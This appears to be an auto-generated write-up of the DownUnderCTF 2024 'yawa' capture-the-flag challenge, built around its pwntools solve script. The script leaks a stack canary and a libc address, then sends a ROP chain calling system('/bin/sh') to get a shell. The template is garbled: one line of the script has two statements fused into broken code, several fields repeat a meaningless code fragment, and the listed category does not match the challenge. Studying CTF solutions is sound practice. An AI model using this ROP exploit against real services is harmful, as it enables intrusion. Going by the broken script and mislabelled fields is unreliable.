# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01CA5581648B68F0`
> Repository: downunderctf/Challenges_2024_Public
> Original path: beginner/yawa/solve/solve.py
> Source: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/beginner/yawa/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Challenges 2024 Public
**Difficulty:** 

## Description

context.log_level = 'debug' conn = process([exe.path])

## Concept

context.log_level = 'debug' conn = process([exe.path])

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

context.log_level = 'debug' conn = process([exe.path])

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *

# context.log_level = 'debug'
if os.getenv('RUNNING_IN_DOCKER'):
    context.terminal = ['/usr/bin/tmux', 'splitw', '-h', '-p', '75']
else:
    gdb.binary = lambda: 'gef'
    context.terminal = ['alacritty', '-e', 'zsh', '-c']

sla  = lambda r, s: conn.sendlineafter(r, s)
sl   = lambda    s: conn.sendline(s)
sa   = lambda r, s: conn.sendafter(r, s)
se   = lambda s: conn.send(s)
ru   = lambda r, **kwargs: conn.recvuntil(r, **kwargs)
rl   = lambda : conn.recvline()
uu32 = lambda d: u32(d.ljust(4, b'\x00'))
uu64 = lambda d: u64(d.ljust(8, b'\x00'))

exe = ELF("./yawa_patched")
libc = ELF("./libc.so.6")

# conn = process([exe.path])
conn = remote('0.0.0.0', 1337)

sla(b'> ', b'1')
se(b'x' * 89)
sla(b'> ', b'2')
r = rl()
canary = uu64(r[-9:-2])  ', b'1')
se(b'y' * 104)
sla(b'> ', b'2')
r = rl()
libc_base = uu64(r[-7:-1]) - 0x29d90
print('libc:', hex(libc_base))

libc.address = libc_base
ret = libc_base + 0x1bc065
pop_rdi = libc_base + 0x1bbea1
bin_sh = next(libc.search(b'/bin/sh'))
system = libc.symbols['system']

sla(b'> ', b'1')
se(b''.join([
    b'y' * 88,
    p64(canary),
    p64(0),
    p64(ret),
    p64(pop_rdi),
    p64(bin_sh),
    p64(system)
]))
sla(b'> ', b'3')

conn.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `downunderctf/Challenges_2024_Public`
- Path: `beginner/yawa/solve/solve.py`
- Commit: `f2797a33d8f5851508f37e854afceedf85eee8a3`
- URL: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/beginner/yawa/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
